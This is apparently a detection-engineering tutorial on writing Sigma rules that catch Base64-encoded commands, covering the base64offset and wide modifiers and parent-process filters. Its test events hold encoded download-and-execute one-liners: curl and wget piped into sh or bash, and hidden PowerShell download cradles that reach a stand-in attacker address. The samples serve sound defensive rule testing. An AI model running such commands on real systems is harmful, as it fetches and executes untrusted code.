# Base64 offsets

> Match Base64-encoded commands at any byte alignment, including PowerShell's UTF-16 encoded commands.

Source: https://detection.studio/docs/deeper/encoded

Base64-encoding a command is the cheapest obfuscation there is. The command still runs, but the URL or tool name you wrote your rule around does not appear in the log. A rule that looks for the literal string sees nothing. Sigma's `base64` modifier looks like the fix, but it encodes the string at one of three possible alignments, padding included, so it misses most real commands. `base64offset` covers all three.

> [!TIP] Do this
> 1. Search encoded text with `CommandLine|base64offset|contains`, and add `wide` for PowerShell: `CommandLine|wide|base64offset|contains`.
> 2. Exclude by parent process or path in a [filter file](https://detection.studio/docs/filtering), not by text the attacker writes inside the encoded blob.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Linux process creation](https://detection.studio/docs/sources/linux-macos#linux-process-creation) | A process calls `execve` or `execveat` successfully and starts running another program | Sysmon for Linux event 1, auditd `execve` rules, or an EDR sensor |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy) |

## Base64 bit groups

Base64 reads its input three bytes at a time, splits those 24 bits into four groups of six, and maps each group to one character of `A-Z`, `a-z`, `0-9`, `+` and `/`. For `htt`, the bytes `0x68 0x74 0x74` become the groups 26, 7, 17 and 52, which encode as `aHR0`. The trailing `p` starts a new group that gets padded with `=`, so `http` encodes to `aHR0cA==`. Hover a character in the explorer to trace its bits.

<Base64Explorer text="http" :offsets="false" />

The original string is absent from the encoded text, so `contains: 'http'` cannot match it. Because each output character mixes bits from neighbouring bytes, the encoding of a word changes depending on the bytes in front of it. A rule has to allow for that shift.

## The naive rule

The usual first rule looks for URLs on Linux command lines. Each test event decodes a script and pipes it straight into a shell, the way a dropper or a copy-pasted install one-liner would.

```sigma live exercise focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Only the harmless event passes, and only because nothing in it looks like a URL. Before reading on, try to fix the rule in the editor by adding `|base64` between `CommandLine` and `|contains`, then watch the completion bar.

## Fixing it with `base64offset`

Your edit still matches nothing, because the `base64` modifier encodes the whole value once, padding included. `http://` becomes `aHR0cDovLw==`, and that string only appears when `http://` is the whole encoded value. In a real command the URL sits somewhere in the middle, and depending on how many bytes come before it, it falls at one of three positions in a three-byte group and encodes three different ways.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

Move `http://` along by one or two bytes in the explorer below to see it happen. The dashed characters at each edge mix in bits from the neighbouring bytes, so they change with context, while the solid middle stays fixed for a given offset. That stable middle is the fragment `base64offset` searches for.

<Base64Explorer text="http://" :offset="1" />

Change `|base64` to `|base64offset` in the editor and all four events pass. Here is the fixed rule.

```sigma live focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

The converted query turns the two values into six wildcard patterns. A hand-written list with one offset missing raises no error and skips every command that falls on that offset, so let the modifier generate them. Keep plain `base64` for values at the start of the encoded text, such as a fixed file header.

## PowerShell and UTF-16

PowerShell adds a twist. Its [`-EncodedCommand`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) switch expects Base64 of UTF-16LE text, so every ASCII letter is followed by a zero byte and the encoding looks nothing like the Linux examples above. The `wide` modifier handles that by converting the value to UTF-16LE before `base64offset` encodes it. Matching the encoded content also means it does not matter whether the attacker spelled the switch `-e`, `-ec` or `-enc`.

In this example a monitoring agent runs an encoded command against `http://127.0.0.1` every few minutes. The obvious first attempt excludes it by that local URL.

```sigma live exercise focus="15-19"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The last event shows the problem. It requests `http://127.0.0.1/` first and then downloads a script from outside, and because `filter_local` matches anywhere in the command, it hides the real download too. Any attacker who guesses the exclusion can add a local request and walk straight past the rule. Before reading on, try to fix it in the editor. The health check comes from one specific parent process, and the decoy does not.

## Excluding by parent

> [!SUCCESS]- Show the answer
> Anchor on the parent process, as the attacker can't write it into the command line. Then move the exclusion out of the rule and into a filter file. The monitoring agent is a fact about your environment rather than about the technique. It will trip your other PowerShell rules as well. A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) names the rules it applies to by `id`, and the converter adds its condition to each of them.

```sigma live focus="2"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```
```yaml filter focus="6-12"
title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
```

The filter becomes a `NOT (...)` clause on the converted query, and the decoy still alerts because it runs under `cmd.exe` rather than the monitoring agent. The next time the agent trips a different rule, you add one ID to `rules:` and you are done.

Open the converted Splunk query for this rule and filter, which runs to 542 characters with nine encoded fragments. Your reviewer couldn't tell `http://127.0.0.1` from `http://127.0.0.2`, whereas in the filter file the same change is a one-line diff that anyone can read. That's the main reason to keep exclusions for encoded rules in Sigma rather than in the SIEM.

## Hunting tips

Collect PowerShell event 4104 alongside the command line, as script block logging records the decoded text of an `-EncodedCommand` and of payloads unpacked with XOR, ROT13 or Base64 at run time. Mandiant's write-up also notes that PowerShell 5.0 logs blocks that match its list of suspicious techniques at warning level even when script block logging is off, so check for warning-level 4104 events before you assume you have nothing.

`base64offset` only finds text that the Base64 carries unchanged. Gzip it first and the URL is gone, but the gzip header (`1f 8b 08`) encodes to `H4sI` at the start of the blob, which SigmaHQ's gzip rule pairs with `FromBase64String` and `MemoryStream`. Reversed strings beat it too, and mdecrevoisier's service rule looks for `gnirtS46esaBmorF` in new services for that reason.

Long scripts split across several 4104 records, and token-level obfuscation survives script block logging. Daniel Bohannon's Revoke-Obfuscation reassembles the blocks with `Get-RvoScriptBlock` and scores each script for obfuscation, which suits a weekly hunt better than a rule.

## Testing with Atomic Red Team

The [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) encodes a PowerShell command and runs it with `-EncodedCommand`. Its default command holds no URL, so pass one that does. The command below only prints the address, and the Windows rule should still find it.

```powershell
$guid = 'a50d5a97-2531-499e-a1de-5544c74432c6'
$url = @{ powershell_command = 'Write-Host https://example.com' }
Invoke-AtomicTest T1027 -TestGuids $guid -InputArgs $url
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [PowerShell Command Execution](https://detection.studio/labs/replay?test=T1059.001-17) | 5, up to high |
| [ATHPowerShellCommandLineParameter -EncodedCommand parameter variations](https://detection.studio/labs/replay?test=T1059.001-15) | 22, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [PowerShell Base64 Encoded IEX Cmdlet](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_iex.yml) | SigmaHQ/sigma | `base64offset` for UTF-8 `IEX`, plus hand-written UTF-16 fragments where this page uses `wide` |
| [PowerShell Base64 Encoded FromBase64String Cmdlet](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_frombase64string.yml) | SigmaHQ/sigma | An encoded command that decodes a second layer |
| [Suspicious Encoded PowerShell Command Line](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml) | SigmaHQ/sigma | The first characters of common encoded scripts after `-e`, such as ` JAB` for a leading `$` |
| [Suspicious FromBase64String Usage On Gzip Archive](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_frombase64string_archive.yml) | SigmaHQ/sigma | Gzip payloads that `base64offset` cannot see, through the `H4sI` header |
| [Linux Base64 Encoded Pipe to Shell](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_base64_execution.yml) | SigmaHQ/sigma | `base64` piped into `sh` or `bash`, whatever the payload says |
| [Base64 MZ Header In CommandLine](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_inline_base64_mz_header.yml) | SigmaHQ/sigma | A Windows executable passed inline as Base64 |
| [Suspicious Encoded Scripts in a WMI Consumer](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/wmi_event/sysmon_wmi_susp_encoded_scripts.yml) | SigmaHQ/sigma | `base64offset` on Sysmon WMI consumer destinations |
| [Encoded PowerShell payload deployed via service](https://github.com/mdecrevoisier/SIGMA-detection-rules/blob/main/windows-os/win-os-payload%20encoded%20PowerShell%20deployed%20via%20service.yaml) | mdecrevoisier/SIGMA-detection-rules | Events 4697 and 7045 with `FromBase64String`, reversed too (experimental) |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [SigmaHQ: Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [Daniel Bohannon: Revoke-Obfuscation](https://github.com/danielbohannon/Revoke-Obfuscation)
- [PowerShell: about_Logging_Windows](https://github.com/MicrosoftDocs/PowerShell-Docs/blob/main/reference/7.5/Microsoft.PowerShell.Core/About/about_Logging_Windows.md)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
